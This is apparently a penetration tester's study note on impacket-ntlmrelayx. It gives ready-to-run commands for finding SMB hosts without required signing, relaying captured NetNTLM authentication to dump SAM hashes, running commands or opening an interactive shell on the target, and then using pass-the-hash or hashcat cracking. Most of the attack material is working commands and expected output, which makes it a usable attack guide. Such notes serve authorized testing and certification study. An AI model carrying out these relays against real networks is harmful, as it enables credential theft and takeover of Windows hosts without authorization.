# ntlmrelayx

## When

A Windows host sends you a NetNTLM authentication and you want to forward it to another host instead of cracking it. Classic SMB relay only.

## Goal

Relay the victim's authentication to an SMB target that does not require signing, and act as the victim there.

## Requirements

```text
SMB signing NOT required on the target   # otherwise the relay fails
An authentication to relay               # from a host you control
Target reachable from your machine       # the relay is a live connection
```

### Find targets without signing

```shell
nxc smb <range> -u '' -p '' --gen-relay-list targets.txt
nmap <ip> -p 445 --script smb2-security-mode
```

```text
|_    Message signing enabled but not required     ← relay works
|_    Message signing enabled and required         ← relay fails
```

> `nxc` shows `signing:True` even when signing is only "enabled but not required". Trust `nmap` or `--gen-relay-list`. Domain Controllers require signing: relay to member servers.

## Usage

```shell
impacket-ntlmrelayx -tf targets.txt -smb2support
```

> Default action: dump the SAM of the target if the relayed user is local admin there.

```shell
impacket-ntlmrelayx -tf targets.txt -smb2support -c "whoami"
impacket-ntlmrelayx -tf targets.txt -smb2support -i
```

> `-c` runs a command, `-i` opens an interactive SMB shell. Both need the relayed user to be local admin.

```shell
impacket-ntlmrelayx -t <target-ip> -smb2support
```

> Single target instead of a list.

## Flags

```text
-tf <file>       targets, one per line
-t <target>      single target
-smb2support     SMB2 support, needed on modern Windows
-c <command>     run a command on the target
-i               interactive SMB shell
-l <dir>         directory for loot
-of <file>       output file for hashes
```

## Order of operations

```text
1. nxc smb <range> --gen-relay-list targets.txt
2. impacket-ntlmrelayx -tf targets.txt -smb2support
3. dir \\<your-ip>\share          # on the host you control
```

> Start the relay before the trigger. If the trigger runs first, the authentication is lost and you have to repeat it.

## What you get

```text
Relayed user is local admin on the target   → SAM dump, then pass-the-hash
Relayed user is a normal user               → no dump, look for a host where they are admin
Relayed user is a Domain Admin              → full control of the target
```

## Common mistakes

```text
Target requires signing                → silent failure
Relaying back to the victim itself     → blocked by Windows (loopback)
Using the NetNTLMv2 hash for PtH       → it must be cracked first
Trigger before the relay is listening  → the authentication is lost
```

## Next

| Finding | Go to |
| --- | --- |
| Relayed as local admin | SAM dump, then [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/Pass the Hash\|Pass the Hash]] |
| Relayed as a normal user | find a host where the victim has more rights |
| Want to crack instead | `hashcat -m 5600` on the captured hash |
| Full procedure | [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/NTLM Relay\|NTLM Relay]] |

## Related

- [[Responder|Responder]]
- [[OSCP/TTP/🗄️ Active Directory/Lateral Movement/NTLM Relay|NTLM Relay]]
- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/139,445 SMB/SMB|SMB]]
